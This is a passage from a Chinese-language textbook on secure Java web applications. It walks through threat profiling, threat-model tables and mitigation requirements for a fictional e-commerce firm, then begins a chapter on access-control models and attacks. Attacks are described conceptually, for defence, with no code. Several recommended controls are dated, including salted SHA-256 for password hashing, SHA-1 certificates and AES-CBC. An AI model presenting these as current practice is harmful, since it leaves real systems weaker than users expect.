安全合规性是 Panthera 的重要目标之一。美国各地的商家都受到其收单银行和支付品牌的推动，以遵守 PCI-DSS 标准的要求。Panthera 的收单银行 BancoAmerica 要求其符合 PCI 要求，以便接受信用卡交易。Panthera 还担心对泄露客户信用卡信息的实体处以巨额罚款。最近几次，大型商家和信用卡处理商的客户信用卡信息被盗的事件屡见不鲜。这些实体因安全泄露而被处以重罚。

### 6.3 威胁分析

#### 6.3.1 威胁画像

Panthera 的管理层和运营利益相关者已识别应用程序的关键信息资产、安全目标和广泛安全要求。威胁画像是 Web 应用程序风险评估过程中的下一个逻辑且重要的步骤。威胁画像是识别一系列威胁场景、构想和记录针对关键信息资产威胁的过程。威胁画像阶段通过纳入组织中的某些重要利益相关者（如应用程序架构师和信息安全专业人员）而变得更加有效。这些利益相关者能够根据组织的要求提供更清晰的技术安全观点。

虽然威胁画像应尽可能全面非常重要，但必须考虑到在初始阶段无法构想所有可能的威胁。随着应用程序和设计的变更或在进行应用程序安全测试时，多个威胁场景可能会发生变化。威胁画像需要根据这些变化进行更新，并且可能需要根据相同情况制定保护策略。

表 6.3 显示了 Panthera 威胁画像阶段的结果。

## 表 6.3 Panthera 电子商务应用程序的威胁画像

| 资产名称 | 威胁行为体 | 威胁访问 | 威胁描述 | 威胁动机 | 威胁结果 |
| :--- | :--- | :--- | :--- | :--- | :--- |
| 客户信息（姓名、地址、电子邮件、电话） | 恶意应用程序用户 | 通过 Internet — 使用网络访问的人类行为体 | 攻击者可以使用应用程序其他合法用户的用户账户 | 故意 | 客户信息机密性丢失 |
| 客户信用卡信息（PAN 和 CVV2） | 应用程序用户、外部攻击者、恶意内部人员 | 通过 Internet — 具有网络访问权限的人类行为体 | 攻击者可能在存储或传输期间访问客户信用卡信息 | 故意 | 客户信用卡信息机密性丢失 |
| 库存信息 | 应用程序管理用户 | 通过 Internet | 员工可能会修改或销毁库存信息，这可能会导致 Panthera 遭受损失 | 故意和意外 | 库存信息完整性和可用性丢失 |
| 礼品卡信息 | 攻击者 | 通过 Internet | 攻击者可能访问存储在数据库中的礼品卡信息，如果泄露，可能导致 Panthera 损失数百万美元 | 故意 | 礼品卡信息机密性丢失 |





### 表 6.3（续）Panthera 电子商务应用程序威胁概况

| 资产名称 | 威胁行为体 | 威胁访问 | 威胁描述 | 威胁动机 | 威胁结果 |
|---|---|---|---|---|---|
| 客户信息（客户订单信息） | 应用程序管理员用户 | | 组织内不满的员工可能会修改或销毁客户订单编号，并给 Panthera 带来巨大的运营障碍 | 故意 | 客户订单信息的完整性和可用性丢失 |
| 库存信息 | 攻击者（外部） | | 攻击者可能会访问应用程序的管理界面以修改或销毁库存信息 | 故意 | 库存信息的完整性和可用性丢失 |
| 礼品卡信息 | 应用程序管理员用户 | | 拥有礼品卡信息访问权限的应用程序管理员用户可能会利用该信息谋取私利，并给 Panthera 造成重大财务损失 | 故意 | 机密性丢失 |

#### 6.3.2 威胁建模

众所周知，威胁建模过程旨在回答威胁的 _如何_ 部分，以了解威胁及其对 Web 应用程序及其环境的影响。虽然威胁概况是对威胁及其对 Web 应用程序潜在影响的基本了解，但威胁建模成为一个技术阶段，详细说明各种漏洞和利用方式，以了解 Web 应用程序中的关键信息资产可能如何被攻破。威胁建模阶段还旨在通过捕获严重性和攻击难易程度的详细信息来捕获影响。在随后为 Web 应用程序制定适当的保护策略时，需要这些信息。让我们现在探讨 Panthera 识别的单个威胁概况的威胁模型。威胁模型将根据利用的严重性进行分类。该威胁概况的高严重性威胁模型列于表 6.4 中。所有其他已识别威胁概况和场景的威胁模型可以以类似方式开发。

该威胁概况的中等严重性威胁模型列于表 6.5 中，而低严重性威胁模型列于表 6.6 中。

### 6.4 风险缓解策略—Panthera 电子商务应用程序详细安全功能的制定

风险缓解策略本质上要求，基于威胁概况和威胁建模过程的结果，确定、制定和设计关键信息资产的控制措施。在威胁建模阶段，已列出几种可能的漏洞作为预设利用场景的原因。需要根据这些漏洞设计、开发和测试控制措施。但是，必须注意的是，应用程序设计和规范可能会在应用程序开发生命周期过程中发生变化。在这些点上，可能有必要重新审视先前进行的风险评估，并根据需要进行更新。

Panthera 的风险缓解策略考虑了威胁建模过程的结果、Web 应用程序安全的行业最佳实践，以及 PCI-DSS 和 PA-DSS 的某些特定适用要求，因为它们是 Panthera 业务适用的安全合规标准。

#### 6.4.1 身份验证和授权

_身份验证_ 可以简洁地定义为系统识别其用户的机制。身份验证旨在识别系统的用户，验证他们是否确实是系统的一部分，并确保他们是他们声称的那个人。身份验证通常通过使用“用户名”和“密码”来建立，其中“用户名”用于识别用户，“密码”用作证明用户身份的手段。身份验证和授权过程的概念和实现将在第 7 章中详细介绍。

基于威胁建模过程和合规要求，身份验证和授权是 Web 应用程序安全的关键要素。Panthera 电子商务应用程序身份验证和授权机制中要纳入的某些功能已从安全合规要求和行业最佳实践中借鉴，

### 表 6.4 威胁概况的高严重性威胁模型（威胁概况/场景：攻击者可以使用应用程序其他合法电子商务用户的用户帐户）

| 利用 | 可能的漏洞 | 利用的严重性 |
| :--- | :--- | :--- |
| SQL 注入—攻击者可能会使用应用程序的输入构造 SQL 查询，并访问包含用户名和密码的用户数据库，从此，所有用户帐户都会暴露给攻击者。攻击者还可能通过实施此攻击来访问管理员用户帐户，因为管理员的用户信息也将存储在同一数据库中。 | 服务器级别缺乏输入验证<br>缺乏针对数据库的参数化 SQL 请求<br>用户帐户的密码以未加密方式存储在数据库中<br>信息泄露—显示带有数据库查询信息和完整堆栈跟踪的错误消息<br>应用程序配置为使用管理员帐户进行数据库访问 | 高—攻击者可以通过访问数据库来攻破整个数据库。不仅敏感数据暴露给攻击者，而且数据库也可供攻击者使用。这会导致数据库完全被攻破。 |
| 存储型跨站点脚本—攻击者可以将恶意 JavaScript 输入应用程序的用户备注输入区域。Panthera 电子商务应用程序上销售的每个产品都有用户备注区域，用于评分和产品推荐。恶意 JavaScript 可能导致从拒绝服务到会话劫持的任何后果。 | 服务器级别数据缺乏输入验证<br>缺乏输出编码 | 高—存储型跨站点脚本是一种更具破坏性的攻击，因为应用程序的大多数用户可能会受到其影响。攻击者可能会注入恶意 JavaScript，该脚本可能会将用户从应用程序重定向到另一个网站。精心构建的 JavaScript 还可能导致 Web 服务器因请求过多而崩溃，从而导致拒绝服务。 |

此外，还基于威胁建模过程的结果。Panthera 电子商务应用程序的身份验证和授权要求基于以下内容实现：

- 基于角色的访问控制
- 密码管理和策略
- 会话管理
- 用户凭据存储
- 其他措施

##### 6.4.1.1 基于角色的访问控制

基于角色的访问控制 (RBAC) 是一种访问控制系统，其中系统特定资源的授权是基于个人在组织中执行的角色给予的。例如，执行 Panthera 会计和计费功能的用户只

### 表 6.5 威胁概况的中等严重性威胁模型

| 利用 | 可能的漏洞 | 利用的严重性 |
|---|---|---|
| 反射型跨站点脚本—攻击者可能会在 Web 应用程序中发现反射型 XSS 漏洞，并能够传播钓鱼电子邮件，其中毫无戒心的客户会向攻击者提供会话信息，从而危及他们在电子商务网站上的帐户。 | 服务器级别数据缺乏输入验证 缺乏输出编码 | 中等—攻击者可能能够窃取系统中某些用户的会话，并访问他们的用户配置文件、密码和交易历史记录，并代表他们执行操作。 |
| 会话篡改—攻击者可能能够猜测不同用户的会话 ID，并能够通过会话劫持访问不同用户的用户帐户。 | 缺乏强会话标识符 会话标识符在 GET 数据中传输 未为空闲会话实现会话超时 | 中等—攻击者可能能够窃取系统中某些用户的会话，并访问他们的用户配置文件、密码和交易历史记录，并代表他们执行操作。攻击者还可以使用此攻击访问管理员用户界面和帐户。 |
| 跨站点请求伪造—攻击者可能会强制已登录用户在用户不知情的情况下执行请求，从而非法代表用户执行操作。 | 每个请求缺乏随机请求令牌 服务器级别缺乏输入验证。 | 中等—攻击者将能够从一些电子商务应用程序用户那里获取用户信息。 |
| 暴力破解应用程序密码或密码猜测—如果密码容易被猜测，攻击者可能能够暴力破解客户密码或猜测多个客户密码。 | 应用程序未强制执行密码强度。应用程序未强制执行密码强度和复杂性。密码管理—应用程序未实现密码管理功能，如密码过期和密码重置。 | 中等—大多数客户，如果没有应用程序的帮助，会使用简单的密码，例如他们的姓名或“123456”作为密码。攻击者非常了解这一现象，并将利用弱用户名和密码来访问敏感信息，例如用户帐户信息、交易历史记录和存储的用户信用卡信息。 |





| 漏洞利用 | 可能的漏洞 | 漏洞利用的严重性 |
|---|---|---|
| 用户网络中的攻击者也可能拦截携带应用程序用户凭据的网络流量。 | 传输数据缺乏加密——在没有加密机制的情况下，通过互联网传输的用户凭据信息可能被攻击者捕获。 | 低——此次攻击将影响少数用户，因为这不是一种能够危及多个用户账户的攻击。攻击者需要捕获未加密的网络流量，且需与用户处于同一网络中。 |

需要访问应用程序的报告部分，因此无权查看/修改系统中的任何其他数据。

- Panthera 电子商务 Web 应用程序的访问将基于基于角色的访问控制系统。
- 系统授权将基于访问控制矩阵进行配置。关键操作的某些 URL 将仅限于有权访问所述资源的用户。
- 所有用户（包括电子商务应用程序中的购物者）都将使用唯一用户名和强密码进行标识。

##### 6.4.1.2 密码管理和策略

作为 Web 应用程序密码策略的一部分，将实现以下功能：

- Panthera 电子商务 Web 应用程序的密码强度最少为八个字符，包含字母数字和特殊字符。此密码强度要求将在 Web 应用程序的所有用户中强制执行。
- 应用程序的管理用户将被强制每 30 天或更早更改一次密码。
- 电子商务购物者的账户在连续六次无效登录尝试后将被锁定。
- 管理用户的账户在三次无效登录尝试后将被锁定。
- 电子商务应用程序客户的密码重置可以通过回答密码验证问题来完成，成功完成后将生成新密码并发送到用户的注册电子邮件账户。用户必须在接下来的 24 小时内使用新密码激活账户。如果这些过程失败，用户必须联系 Panthera 的用户管理团队重置用户凭据，并在用户管理团队验证后进行。用户必须在首次使用该临时密码登录后立即更改它。
- Panthera 电子商务 Web 应用程序的管理用户账户只能由应用程序超级管理员重置。
- Panthera 电子商务应用程序的管理用户不得使用之前五次使用过的密码。

新电子商务应用程序客户必须输入所有必要详细信息，包括用户名、所选密码、地址、电话、电子邮件地址等。用户注册后，一封电子邮件将发送到用户指定的电子邮件地址。用户必须点击提供的链接以执行初始登录。激活链接将在 12 小时后过期。

##### 6.4.1.3 会话管理

作为 Panthera 电子商务应用程序会话管理的一部分，将实现以下功能：

- 将使用 Web/应用程序服务器提供的内置会话管理功能来创建会话处理程序。不会编写单独的会话处理程序。这样做是为了防止会话处理程序可被预测。
- 电子商务应用程序所有用户的会话空闲时间将设置为 5 分钟。
- 在向应用程序发出登录请求之前，必须先使现有会话失效。这样做是为了防止会话固定攻击。

##### 6.4.1.4 用户凭据存储

作为 Panthera Web 应用程序的一部分，将为用户凭据的存储实施以下安全措施：

- 用户密码将以加密格式存储在用户数据库表中。SHA-256 正在被考虑作为用于对存储在数据库中的密码进行哈希处理的单向哈希函数。
- 用户将被要求创建密码问题和密码答案，以防忘记密码。密码答案将使用 SHA-256 哈希函数进行哈希处理。

##### 6.4.1.5 其他措施

将纳入 Panthera 电子商务应用程序的其他安全措施（涉及身份验证和授权）如下：

- Web 应用程序的每个页面都将有一个注销页面。
- 所有用户身份验证页面都需要通过加密通道进行。将为此实施 SSL/TLS。

* 单向哈希函数是一种数学函数，它接受可变长度的输入字符串并将其转换为固定长度的二进制序列，从而使原始字符串对个人不可读。单向哈希函数之所以如此命名，是因为将字符串转换为二进制序列的过程是不可逆的。单向哈希函数在本书第 8 章中有详细介绍。

用户注册页面将配备 CAPTCHA*，以确保表单提交不会通过机器人执行，这可能导致请求过载进而造成拒绝服务。

#### 6.4.2 Panthera 电子商务应用程序的加密实现

密码学（有时也称为密码学）可以定义为隐藏信息的实践和研究。密码学用于使文本或数据仅对授权个人可读，而对查看所述文本或数据的所有其他个人不可读。加密是通过加密算法并在密钥的辅助下对数据进行处理，使其不可读的过程；解密是使用相同的加密算法和密钥对数据进行处理，使其可读的过程。密码学是保护存储数据和传输数据的关键要素。作为风险评估过程的一部分，潘泰拉已识别出一些需要加密以防范 Web 应用程序攻击的关键信息资产。以下是将构建到潘泰拉电子商务应用程序中的加密功能：

- 静态数据加密
- 传输中数据加密
- 加密密钥管理

##### 6.4.2.1 静态数据加密

将实施以下安全措施来加密和解密静态数据：

- 将对所有需要加密并存储在数据库中的数据实施数据库列级加密。
- 存储 PAN（主账户号）的列（作为信用卡应用程序事务数据库表的一部分）将使用 CBC（密码块链）模式下的 AES 256 位密码进行加密。
- 礼品卡数据库中的礼品卡通行码将使用 CBC 模式下的 AES 256 位加密算法进行加密。
- 用户密码将使用带有强盐的 SHA 256 位单向哈希函数进行哈希处理。
- 用户密码答案将使用带有强盐的 SHA 256 位单向哈希函数进行哈希处理。

##### 6.4.2.2 传输中数据加密

以下是传输中数据加密的实现：

- 用户登录和重新登录将始终通过加密连接进行。
- 将为电子商务应用程序实施传输层安全性，已登录用户的所有活动都将通过加密链路进行。与电子商务应用程序的通信将通过 HTTPS 链路进行。
- 潘瑟拉电子商务应用程序的传输层安全性实现将采用带有 SHA-1 证书的 2048 位 RSA。
- 信用卡信息将通过由支付网关服务器建立的 HTTPS 链路发送到潘瑟拉的支付网关。

##### 6.4.2.3 加密密钥管理

将为潘瑟拉电子商务应用程序实施以下加密密钥管理功能：

- 潘瑟拉将建立两个密钥。一个是数据加密密钥（DEK），用于加密数据库中的信用卡号；另一个是密钥加密密钥（KEK），用于加密数据加密密钥。
- DEK 将是一个对称加密密钥，即用于加密卡号的 AES 256 位密钥
- KEK 将是一个 2048 位 RSA 密钥对，其中公钥将用于加密 DEK。
- DEK 和 KEK 将存储在不同的位置。
- 潘瑟拉计划每年更换一次 DEK 和 KEK
- 潘瑟拉将使用初始化向量（IV）为数据加密过程增加随机性。这些 IV 将与加密过程中的卡号存储在同一数据库表中。

#### 6.4.3 日志记录

日志记录是一种从已配置的系统中捕获事件的机制。系统日志捕获系统事件的详细信息，包括事件类型、受影响的系统、访问系统的用户或设备、时间以及事件的成功/失败状态。系统日志被认为是系统最关键的检测控制措施之一。只有借助日志，才能追踪事件或违规行为。管理员可以打开日志，了解过去发生的任何异常事件，并可能根据事件采取纠正措施。大多数安全最佳实践都认为日志记录至关重要，当前有几种工具（称为日志管理工具）可以监控系统日志并根据日志事件的性质发出警报。Web 应用程序的日志记录也至关重要。Web 应用程序（尤其是面向公众的 Web 应用程序）面临大量流量，监控应用程序的性能相关方面很重要，同样重要的是确保与应用程序安全相关的任何事件都在应用程序日志中被监控和跟踪。大多数 Web 应用程序的日志记录默认由 Web/应用程序服务器执行，但这必须



启用；但是，即使启用后，Web应用程序默认生成的日志也非常基本，并不包含衡量Web应用程序安全事件所需的几个其他细节。Web应用程序的安全日志记录必须通过应用程序的开发进行配置。Java Web应用程序中日志记录实现的技术将在第9章中详细介绍。以下是Panthera Web应用程序日志记录实现的要求：

- Panthera电子商务应用程序的日志应写入文件服务器。日志将以syslog格式生成。

- Panthera电子商务应用程序应记录以下详细信息：
  - Panthera电子商务Web应用程序所有用户的无效访问尝试
  - 用户访问信用卡信息。只有客户以及会计和账单用户可以访问信用卡信息（请参阅访问控制矩阵。）
  - 修改信用卡信息。只有客户有权修改/更新或删除存储在Panthera电子商务应用程序中的信用卡（请参阅访问控制矩阵。）
  - 应用程序管理员用户执行的任何操作
  - Panthera电子商务应用程序中所有用户的密码重置信息
  - 应用程序错误和异常

- Panthera电子商务Web应用程序的日志应配置为捕获以下详细信息：
  - 客户用户名/管理员用户编号
  - IP地址
  - 时间戳
  - 访问的信息
  - 执行的操作
  - 成功/失败指示

- 应用程序日志不应捕获以下信息：
  - 信用卡信息——包括PAN、CVV2或到期日期

- 客户特定详细信息——姓名、电话、电子邮件。客户已获得用于网站的唯一用户名。

#### 6.4.4 安全编码实践

在Web应用程序开发过程中采用安全编码实践是所讨论Web应用程序安全性的最关键要求之一。Java Web应用程序安全编码实践的实现将在第10章中详细介绍。Panthera拟议的电子商务应用程序应采用以下安全编码实践：

- 输入验证和输出编码
- 安全数据库访问
- 错误处理

##### 6.4.4.1 输入验证和输出编码

Web应用程序中的脚本注入和SQL注入攻击依赖于Web应用程序中缺乏用户输入验证和缺乏输出编码。所有用户输入都需要通过强大的服务器端输入验证例程进行验证，以验证用户输入的数据是否符合一组明确允许的输入。还将采用输出编码，以确保恶意用户输入（包含JavaScript）在Web应用程序中呈现为输出时被编码，从而使恶意脚本失效。

##### 6.4.4.2 安全数据库访问

使用原始SQL查询进行数据库调用的应用程序被发现容易受到SQL注入攻击。攻击者可以使用精心构造的SQL查询来覆盖现有的SQL查询并从数据库中提取信息。Panthera的Web应用程序将利用参数化SQL查询，并结合强大的输入验证实现，以确保SQL注入攻击被避免。

##### 6.4.4.3 错误处理

默认Web应用程序错误页面包含对攻击者非常有用的几个关键信息。在多种情况下，默认错误页面还包含有关发生的异常或失败的SQL查询的信息，为攻击者提供宝贵信息，这可能导致Web应用程序随后被攻破。Panthera的电子商务应用程序将实现自定义错误页面，这些页面将仅传达关于Web/应用程序服务器和版本的最少信息。这些自定义错误页面还将配置为不包含应用程序异常及其详细信息的消息，这些消息可能帮助攻击者攻破应用程序。

本书第3部分将详细探讨Java中身份验证和授权、数据保护、日志记录以及安全编码实践的实现。

### 6.5 总结

本章深入探讨了Panthera电子商务应用程序的风险评估阶段。系统特征描述、威胁分析和风险缓解策略的过程已得到举例说明，以典型电子商务应用程序为参考。风险评估活动的结果是创建Web应用程序的详细安全要求，这些要求已在本章中详细说明。安全要求包括身份验证和授权、数据保护（加密）、日志记录以及遵循电子商务Web应用程序安全功能的安全编码实践。

## 构建安全的 Java Web 应用程序

## 第 7 章

## 为Java Web应用程序开发防弹访问控制系统

访问控制是强大信息安全实践的基本组成部分之一。访问控制确保只有经过身份验证和授权的个人才能访问敏感信息。本章深入探讨了访问控制及其要素——身份验证和授权。访问控制的各种概念已得到详细说明。还提供了各种访问控制模型的详细信息。本章随后着重介绍了Web应用程序的访问控制最佳实践，并提供了与访问控制相关的安全合规性要求的视图。最后，本章深入探讨了使用新版Java EE开发强大访问控制系统的过程。

### 7.1 访问控制系统概述

#### 7.1.1 访问控制机制的简史/演变

身份验证和授权这两个术语经常被混用。然而，它们的含义完全不同。身份验证可以定义为向系统识别并证明实体/用户身份的过程。身份验证是一种方法，系统通过该方法将用户识别为系统的实际用户，并允许其访问该系统。身份验证旨在在向用户提供系统访问权限之前回答两个重要问题。这两个问题是“用户是谁？”以及“用户是否真的是他/她所声称的那个人？”例如，当我们每天在互联网上访问电子邮件时，我们会提供用户名和密码。用户名向系统标识用户，并回答身份验证的第一个问题“用户是谁？”电子邮件系统中的用户会有一个特定的用户名用于标识自己。密码是回答“用户是否真的是他/她所声称的那个人？”这个问题的身份验证参数。当用户向系统输入正确密码时，系统理解除了实际用户之外，没有人会知道输入的密码；因此，证明试图访问系统的用户确实是他/她所声称的那个人。

另一方面，授权可以定义为授予某人执行或拥有某物的许可；系统管理员为系统定义哪些用户被允许访问以及分配给他们哪些权限。授权是一种机制，规定用户在系统中可以和不可以做什么。授权定义了系统中用户的边界，并确保用户只能执行其被分配权限的某些任务。

身份验证和授权或许是信息安全最重要的方面。几乎所有信息安全概念都围绕身份验证和授权的基本原则展开。这两个概念结合在一起形成访问控制。访问控制是一个可以称为特定实体使用特定资源的许可或拒绝能力的概念。访问控制主要包括身份验证，它识别试图访问系统的实体并建立获取访问权限的实体的真实性。访问控制还包括授权，它规定经过身份验证的用户可以访问哪些资源以及不可以访问哪些资源。

#### 7.1.2 访问控制概述

如前所述，访问控制是允许或拒绝特定实体使用特定资源的能力。访问控制的性质因所需环境而异。例如，物理访问控制可能包括武装警卫、坚固的锁门和门禁读卡器。网络访问控制可能包括防火墙、入侵防御系统、代理服务器等。要使任何访问控制机制成功，必须具备三个要素：

- 身份验证
- 授权
- 责任追究

##### 7.1.2.1 身份验证

身份验证是确定用户身份并验证用户是否真正是他/她所声称的那个人的过程。身份验证是访问控制最重要的方面之一，因为在允许用户访问其系统或相关实体之前，识别和验证用户凭据至关重要。例如，几种产品的包装上贴有全息图。这种全息图是特定实体或特定产品的独特符号，它标识产品并证明产品是正品而非假冒产品。

从IT安全角度来看，身份验证通常通过用户名和密码进行。系统中的每个用户都会获得一个唯一的用户名或用户ID以及一个密码。用户名/用户ID用于标识用户，密码用于验证用户身份并将其验证到系统中。然而，密码不是验证用户的唯一方式。有四种不同的身份验证因素可用于识别和验证系统中的用户。它们如下：



**用户知道的内容：** 这是一种非常常见的身份验证因素。用户基于其知道的内容进行系统身份验证。例如，用户知道自己的密码或 PIN，因此可以访问系统及其资源。

**用户拥有的内容：** 这是一种流行的身份验证因素，用于需要更高安全级别的系统，例如银行系统。这种身份验证因素依赖于用户拥有的设备或小部件来进行系统身份验证。例如，用户拥有一个每 10 秒生成一个随机数的令牌，用户可以使用该令牌进行系统身份验证。另一个示例是 USB 加密狗，用户可以将其插入系统，系统根据 USB 加密狗中包含的数据对用户进行身份验证。

**用户本身：** 这种身份验证因素在商业领域和国防组织中也越来越流行。这种身份验证因素依赖于用户的物理属性来授予其访问系统的权限。这也常被称为生物识别访问控制。例如，指纹读取器用于扫描用户指纹，如果用户提供的指纹与数据库中注册的指纹匹配，则用户通过系统身份验证。视网膜扫描是另一种生物识别访问控制形式。

**用户所在的位置：** 第四种身份验证因素基于用户在进行系统身份验证时所在的位置。例如，如果用户在企业局域网内，他/她将能够访问局域网提供的一些共享资源；但是，如果同一用户离开企业局域网前往咖啡店并尝试连接，他/她将无法访问。

需要注意的是，这些身份验证因素中的一些会与其他因素结合使用，为用户访问系统提供更强的身份验证级别。例如，企业局域网中的用户可能需要提供密码，同时作为企业局域网的注册用户。某些关键任务系统还要求使用双因素身份验证机制。双因素身份验证利用四种身份验证因素中的两种来为用户提供访问系统的权限。例如，敏感银行应用程序的用户将使用其 USB 加密狗生成的唯一密码，并输入其知道的密码以访问系统。另一个示例是使用密码与用户提供的指纹扫描来访问系统。

##### 7.1.2.2 授权

授权是授予某人执行某事或拥有某物的许可的过程。例如，银行出纳员无法查看银行的人力资源记录和工资记录，因为他/她未获授权查看或编辑这些记录。授权是强访问控制的重要方面。用户经过身份验证并获得系统访问权限；此后，系统应确保用户仅能访问其所需的某些资源。例如，电子商务应用程序的普通用户可以在电子商务网站上进行购买。如果他/她能够创建管理员用户并编辑库存信息，那么电子商务应用程序的授权设计就很糟糕。授权系统确定用户在系统中可以查看（读取）、编辑（更新）、插入（创建）和删除的内容。我们将在本章过程中深入探讨 Java Web 应用程序的授权系统。

##### 7.1.2.3 责任追究

责任追究或许是强访问控制系统最重要的方面之一，但不幸的是，它也是访问控制中实施最少的方面之一。责任追究旨在利用审计跟踪和日志等方法，将系统用户与其在系统上执行的操作关联起来，以确保用户对其在系统上执行的操作负责。例如，如果系统管理员不断创建虚拟用户 ID 并从系统窃取敏感信息，那么如果没有活跃的日志记录机制或审计跟踪，就无法将这些事件追溯到管理员。审计跟踪旨在维持系统中用户操作的一定责任追究水平。我们将在第 9 章详细讨论审计跟踪和日志记录。

#### 7.1.3 访问控制模型

访问控制模型是定义用户如何访问系统资源的框架。这些模型使用访问控制的概念——即身份验证、授权和责任追究——来定义用户访问资源的参数，并强制执行这些定义。存在多种访问控制模型，但我们将讨论三种最流行的访问控制模型：

- 自主访问控制
- 强制访问控制
- 基于角色的访问控制

##### 7.1.3.1 自主访问控制

自主访问控制（通常称为 DAC）基于所有权概念运作。如果用户创建了一个文件，他就是该文件的所有者，被称为数据所有者。数据所有者决定谁可以或不可以访问该文件，以及用户对数据所有者创建的文件拥有什么权限。例如，Bob 创建了一个名为 employees.xls 的文件。他可能希望 Scott 能够读取该文件；因此，他可以指定授予 Scott 读取该文件的权限，但不允许执行其他操作。Scott 不能编辑或删除 Bob 创建的文件。在这种情况下，Bob 是数据所有者，Scott 是 Bob 授权查看其文件的用户。自主访问控制机制通过 ACL 或访问控制列表来强制执行。这些列表包含访问特定文件或资源的规则。它们明确包含允许访问对象（资源）的主体（用户）以及主体对对象拥有的访问权限。自主访问控制被 Windows 和基于 Unix 的操作系统等操作系统用于授予/撤销文件夹、文件和应用程序的权限。

自主访问控制的局限性在于规模和实施。在大型企业场景中，实施这种访问控制模型会非常繁琐，因为可能有数百个文件、文件夹和资源需要配置访问权限。从 Web 应用程序的角度来看，DAC 也很复杂，因为权限和特权是针对每个个人定义的，而不是针对角色定义的，这可能导致为每个文件/文件夹/资源编写大量访问控制规则。

##### 7.1.3.2 强制访问控制

强制访问控制（也称为 MAC）是一种依赖于限制信息传播原则的访问控制模型。MAC 被国防和军事组织以及某些高安全系统使用，在这些系统中，信息机密性至关重要。在强制访问控制系统中，系统中的对象（文件和文件夹）会被分配许可级别。需要访问这些对象的个人必须具有相同或更高的许可级别才能读取/查看数据。根据数据的敏感性，许可级别可以指定为非密、密、秘和绝密。例如，具有密级许可的个人可以读取非密信息，但不能查看秘级或绝密信息。然而，在创建文件或数据时情况会发生变化。较低分类的用户可以创建较高分类的文件。例如，密级用户可以创建秘级或绝密文档，但他们无权读取这些文档。虽然这听起来很奇怪，但防止信息传播的目标得以实现。信息可以自由向内流动，但在未施加某些限制（在此例中为分类）的情况下，不能向外流动。

强制访问控制没有数据所有者或用户对关键信息授权影响的概念。系统控制所有访问（基于分类），用户对访问控制没有控制权。

##### 7.1.3.3 基于角色的访问控制

基于角色的访问控制是访问控制中最流行的模型之一。与 MAC 和 DAC 相比，基于角色的访问控制是一个较新的概念。基于角色的访问控制的基础源于“需要知道”的概念，也称为最小权限原则。在一个组织中，有部门和每个部门的各个角色。基于角色的访问控制主张根据个人角色所需的信息，提供所需的访问权限和特权。例如，人力资源经理没有任何理由查看或编辑销售信息，因此无权访问销售信息。他或她将能够访问人力资源信息以及人力资源经理角色所需的任何其他信息。

基于角色的访问控制与 DAC 不同，因为它没有数据所有者的概念，也没有由数据所有者/管理员自行决定的访问控制。RBAC 基于用户角色的概念运作，对信息的访问是根据个人角色和访问该信息的需求来定义的。

基于角色的访问控制与 MAC 不同，因为它不根据敏感性对数据进行分类，也不要求个人处于特定的许可级别才能查看/编辑/删除/创建数据。RBAC 系统的基本概念是，它提供个人在组织中角色所需的信息访问权限。

### 7.2 为 Web 应用程序开发强大的访问控制系统

#### 7.2.1 针对 Web 应用程序访问控制的攻击

访问控制机制是 Web 应用程序的边界防御。攻击者意识到，获得对应用程序的访问权限是访问应用程序存储、处理或传输的敏感信息的第一步。攻击者一直将精力集中在通过绕过或以其他方式击败 Web 应用程序访问控制来获得对 Web 应用程序的访问权限。这一现象也得到了这样一个事实的助长：多个 Web 应用程序的访问控制机制较差，且充斥着安全漏洞。攻击者已经采取了



对该问题有所认识，并实施了多次攻击，导致应用程序暴露于这些不需要的元素，并且也导致应用程序中其他用户的用户账户被攻破。针对 Web 应用程序访问控制系统的攻击包括以下几种：

- 会话劫持
- 跨站请求伪造
- 会话固定
- 中间人攻击
- 强制浏览

##### 7.2.1.1 会话劫持

会话是 Web 应用程序不可或缺的方面。会话确保无状态的 HTTP 协议能够追踪来自同一用户的多个连接之间的状态。会话使用会话 ID 进行标识，服务器使用会话 ID 来追踪服务器与 Web 应用程序用户之间的通信。当用户登录系统时，会话会提供给用户；当用户退出系统时，会话会被销毁。

会话劫持是指在会话仍在进行时捕获合法用户会话 ID 的技术。攻击者可以通过暴力破解随机会话 ID，直到找到某个用户的合法会话，从而劫持会话。多个 Web 应用程序不会生成强随机会话 ID，因此容易被猜测。例如，某些 Web 应用程序生成的会话 ID 类似于 0001 和 0002，这些是一系列数字或字符，这使得攻击者可以轻松访问另一个用户的会话，因为攻击者可以递增数字来访问系统中其他用户的会话。会话劫持还可以与其他攻击（如网络钓鱼和跨站点脚本攻击）结合进行。

##### 7.2.1.2 跨站请求伪造

跨站请求伪造也称为 CSRF 或 XSRF。跨站请求伪造是针对 Web 应用程序的致命攻击。当攻击者能够在用户不知情的情况下，成功地以用户身份向 Web 应用程序发送一个幽灵请求时，就会发生 CSRF 攻击。例如，用户已登录其银行 Web 应用程序，同时也登录了其电子邮件应用程序。用户收到一封电子邮件，指示他/她访问特定链接。该链接实际上是向银行应用程序发送的隐藏请求，用于将用户账户中的 1000 美元转账到攻击者的账户。如果银行应用程序易受 CSRF 攻击，则该请求将被处理，银行应用程序会将上述金额转账到攻击者的账户。之所以成功，是因为合法用户已使用正确颁发的会话 ID 登录银行应用程序，而用户完全不知道攻击者向银行应用程序发出的请求。虽然从技术上讲，CSRF 不被视为针对访问控制系统的攻击，但该攻击之所以成功，是因为对易受攻击的 Web 应用程序发送了未经身份验证的请求，导致状态更改并可能泄露敏感信息。

##### 7.2.1.3 会话固定

会话固定也是针对 Web 应用程序访问控制的常见攻击。当易受攻击的应用程序在用户登录 Web 应用程序时不使现有会话凭据失效时，就会实施此攻击。例如，Bob 是一名攻击者，他想窃取 Scott 的会话并访问他的电子邮件账户。Bob 访问自己的电子邮件，电子邮件应用程序为此向他颁发了一个会话 ID。然后，Bob 将浏览器重置到登录页面。Scott 看到打开的电子邮件网站浏览器窗口，并登录 Web 应用程序。易受攻击的电子邮件网站使用 Bob 之前已存在的会话（仍然有效）登录 Scott，Bob 利用该会话 ID 恶意访问 Scott 的电子邮件账户。

攻击者可以利用多种社会工程学选项来实施会话固定攻击。网络钓鱼攻击也用于向受害者发送会话固定攻击。

##### 7.2.1.4 中间人攻击

中间人攻击或 MITM 被广泛用于从操作系统、网络设备和 Web 应用程序中窃取用户凭据。当攻击者拦截服务器与客户端之间或两个相互通信的系统之间的通信时，就会实施中间人攻击。Web 应用程序也易受 MITM 攻击，因为用户名和密码凭据是通过 HTTP 协议在网络上传输的。加密服务器与客户端之间的流量是确保拦截网络流量的攻击者无法在网络传输过程中以明文查看用户凭据的流行方法之一。

##### 7.2.1.5 强制浏览

